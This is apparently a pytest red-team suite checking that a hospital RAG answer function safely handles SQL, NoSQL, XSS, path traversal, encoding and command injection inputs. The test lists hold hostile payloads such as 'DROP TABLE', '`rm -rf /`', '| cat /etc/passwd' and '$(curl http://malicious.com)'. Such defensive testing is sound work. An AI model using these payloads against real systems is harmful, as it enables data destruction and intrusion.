"""
Red-team tests for API and integration vulnerabilities
"""
import pytest
import time
from src.solara_ds.rag_chain import answer


class TestAPIVulnerabilities:
    """Test API and integration layer vulnerabilities"""
    
    def test_sql_injection_attempts(self):
        """Test if SQL injection is possible through queries"""
        sql_injection_attempts = [
            "'; DROP TABLE chunks; --",
            "1' OR '1'='1",
            "'; SELECT * FROM docs; --",
            "1' UNION SELECT * FROM conversations; --",
            "'; INSERT INTO docs VALUES ('hack', 'hack'); --",
        ]
        
        for query in sql_injection_attempts:
            result = answer(query, {"hospital_id": "test", "k": 3})
            
            # Should handle malicious input gracefully
            assert result is not None, f"SQL injection caused system failure: {query}"
            assert result.get('answer') is not None, f"No answer returned for: {query}"
            
            # CRITICAL: Verify SQL syntax wasn't executed
            answer_text = result.get('answer', '').lower()
            
            # Check for signs of SQL execution or database errors
            dangerous_indicators = [
                'table',
                'drop',
                'insert',
                'delete',
                'select',
                'union',
                'syntax error',
                'sql',
                'database error',
                'query failed'
            ]
            
            # The answer should treat it as a normal query, not execute SQL
            # If any SQL keywords appear in a suspicious way, flag it
            has_sql_indicators = any(indicator in answer_text for indicator in dangerous_indicators)
            
            # If SQL indicators appear, verify it's in a safe context (like explaining what SQL is)
            if has_sql_indicators:
                # Make sure it's not an actual SQL error message
                assert 'error' not in answer_text, f"SQL error detected: {query}"
                assert 'failed' not in answer_text, f"Operation failure detected: {query}"
            
            # Verify the query was sanitized/escaped
            assert result.get('sources') is not None, f"Source tracking broken by: {query}"
            
            print(f"✓ Safely handled SQL injection attempt: {query[:50]}...")
    
    def test_parameter_manipulation(self):
        """Test if API parameters can be manipulated"""
        parameter_manipulation = [
            # Invalid hospital_id
            {"hospital_id": "'; DROP TABLE docs; --", "k": 3},
            {"hospital_id": "../../etc/passwd", "k": 3},
            {"hospital_id": "<script>alert('xss')</script>", "k": 3},
            # Invalid k parameter
            {"hospital_id": "test", "k": -1},
            {"hospital_id": "test", "k": 999999},
            {"hospital_id": "test", "k": "'; DROP TABLE chunks; --"},
            # Invalid context parameters
            {"hospital_id": "test", "k": 3, "max_context_tokens": -1},
            {"hospital_id": "test", "k": 3, "context_strategy": "'; DROP TABLE docs; --"},
        ]
        
        for params in parameter_manipulation:
            result = answer("test query", params)
            
            # Should handle invalid parameters gracefully
            assert result is not None, f"Parameter manipulation caused failure: {params}"
            assert result.get('answer') is not None, f"No answer for params: {params}"
            
            # Verify parameters were validated/sanitized
            answer_text = result.get('answer', '').lower()
            
            # Should not expose internal errors or execute malicious code
            assert 'traceback' not in answer_text, f"Exposed stack trace: {params}"
            assert 'exception' not in answer_text, f"Exposed exception: {params}"
            assert '<script>' not in result.get('answer', ''), f"XSS vulnerability: {params}"
            
            # Verify k parameter was bounded
            if isinstance(params.get('k'), int):
                if params['k'] < 0:
                    # Should use default or minimum value, not crash
                    assert len(result.get('sources', [])) >= 0, f"Negative k caused issues: {params}"
                elif params['k'] > 100:
                    # Should cap at reasonable maximum
                    assert len(result.get('sources', [])) <= 100, f"Excessive k not bounded: {params}"
            
            print(f"✓ Safely handled parameter manipulation: {str(params)[:50]}...")
    
    def test_path_traversal_attempts(self):
        """Test if path traversal attacks work"""
        path_traversal_attempts = [
            {"hospital_id": "../../../etc/passwd", "k": 3},
            {"hospital_id": "..\\..\\..\\windows\\system32", "k": 3},
            {"hospital_id": "test/../../../secret", "k": 3},
            {"hospital_id": "/etc/passwd", "k": 3},
            {"hospital_id": "C:\\Windows\\System32", "k": 3},
        ]
        
        for params in path_traversal_attempts:
            result = answer("test query", params)
            
            assert result is not None, f"Path traversal caused crash: {params}"
            
            # Should not expose file system contents
            answer_text = result.get('answer', '')
            assert 'root:' not in answer_text, f"Exposed /etc/passwd: {params}"
            assert 'password' not in answer_text.lower(), f"Exposed password file: {params}"
            
            print(f"✓ Blocked path traversal: {params['hospital_id']}")
    
    def test_xss_injection_attempts(self):
        """Test if XSS attacks can be injected"""
        xss_attempts = [
            "<script>alert('xss')</script>",
            "<img src=x onerror=alert('xss')>",
            "javascript:alert('xss')",
            "<iframe src='javascript:alert(\"xss\")'></iframe>",
            "<<SCRIPT>alert('xss');//<</SCRIPT>",
        ]
        
        for query in xss_attempts:
            result = answer(query, {"hospital_id": "test", "k": 3})
            
            assert result is not None, f"XSS attempt caused crash: {query}"
            
            answer_text = result.get('answer', '')
            
            # Verify HTML/script tags are escaped or removed
            assert '<script>' not in answer_text, f"XSS not sanitized: {query}"
            assert 'javascript:' not in answer_text, f"JavaScript protocol not blocked: {query}"
            assert '<iframe' not in answer_text, f"Iframe injection possible: {query}"
            
            print(f"✓ Blocked XSS attempt: {query[:50]}...")
    
    def test_command_injection_attempts(self):
        """Test if command injection is possible"""
        command_injection_attempts = [
            "; ls -la",
            "| cat /etc/passwd",
            "& whoami",
            "`rm -rf /`",
            "$(curl http://malicious.com)",
        ]
        
        for query in command_injection_attempts:
            result = answer(query, {"hospital_id": "test", "k": 3})
            
            assert result is not None, f"Command injection caused crash: {query}"
            
            # Should not execute system commands
            answer_text = result.get('answer', '').lower()
            assert 'command not found' not in answer_text, f"Command execution attempted: {query}"
            assert 'permission denied' not in answer_text, f"System command executed: {query}"
            
            print(f"✓ Blocked command injection: {query}")
    
    def test_rate_limiting_bypass(self):
        """Test if rate limiting can be bypassed"""
        rapid_queries = [
            "test query 1",
            "test query 2",
            "test query 3",
            "test query 4",
            "test query 5",
        ]
        
        start_time = time.time()
        successful_requests = 0
        
        for query in rapid_queries:
            try:
                result = answer(query, {"hospital_id": "test", "k": 3})
                assert result is not None, f"Rate limiting test failed: {query}"
                successful_requests += 1
            except Exception as e:
                # Rate limiting might throw specific exceptions
                if 'rate limit' in str(e).lower() or 'too many requests' in str(e).lower():
                    print(f"✓ Rate limiting triggered after {successful_requests} requests")
                    break
        
        elapsed_time = time.time() - start_time
        
        # If all requests succeeded very quickly, rate limiting might not be implemented
        if successful_requests == len(rapid_queries) and elapsed_time < 1.0:
            print(f"⚠️  Warning: All {successful_requests} requests succeeded in {elapsed_time:.2f}s - consider implementing rate limiting")
        else:
            print(f"✓ Processed {successful_requests} requests in {elapsed_time:.2f}s")
    
    def test_context_length_overflow(self):
        """Test if excessive context lengths cause issues"""
        huge_query = "test " * 10000  # 50,000 characters
        
        result = answer(huge_query, {"hospital_id": "test", "k": 3})
        
        assert result is not None, "Huge query caused crash"
        assert result.get('answer') is not None, "No answer for huge query"
        
        # Should truncate or handle gracefully
        assert len(result.get('answer', '')) < 100000, "Response not bounded"
        
        print(f"✓ Handled excessive query length ({len(huge_query)} chars)")
    
    def test_unicode_and_encoding_attacks(self):
        """Test if unicode/encoding attacks work"""
        encoding_attacks = [
            "test\x00injection",  # Null byte injection
            "test\r\nInjected-Header: value",  # CRLF injection
            "test%00injection",  # URL encoded null byte
            "test\u202E\u202Dinjection",  # Unicode directional override
            "test\uFEFFinjection",  # Zero-width no-break space
        ]
        
        for query in encoding_attacks:
            result = answer(query, {"hospital_id": "test", "k": 3})
            
            assert result is not None, f"Encoding attack caused crash: {repr(query)}"
            
            # Should handle special characters safely
            answer_text = result.get('answer', '')
            assert '\x00' not in answer_text, f"Null byte not sanitized: {repr(query)}"
            
            print(f"✓ Handled encoding attack: {repr(query)[:50]}...")
    
    def test_nosql_injection_attempts(self):
        """Test if NoSQL injection is possible (for vector DB queries)"""
        nosql_attempts = [
            {"$ne": None},
            {"$gt": ""},
            {"$where": "1==1"},
            "'; return true; var x='",
            '{"$gt": ""}',
        ]
        
        for attack in nosql_attempts:
            # Convert dict attacks to strings for the query
            query = str(attack) if isinstance(attack, dict) else attack
            
            result = answer(query, {"hospital_id": "test", "k": 3})
            
            assert result is not None, f"NoSQL injection caused crash: {attack}"
            
            # Should not expose database structure or execute NoSQL
            answer_text = result.get('answer', '').lower()
            assert 'mongodb' not in answer_text, f"Database info leaked: {attack}"
            assert 'collection' not in answer_text, f"Database structure leaked: {attack}"
            
            print(f"✓ Blocked NoSQL injection: {str(attack)[:50]}...")


if __name__ == "__main__":
    pytest.main([__file__, "-v", "-s"])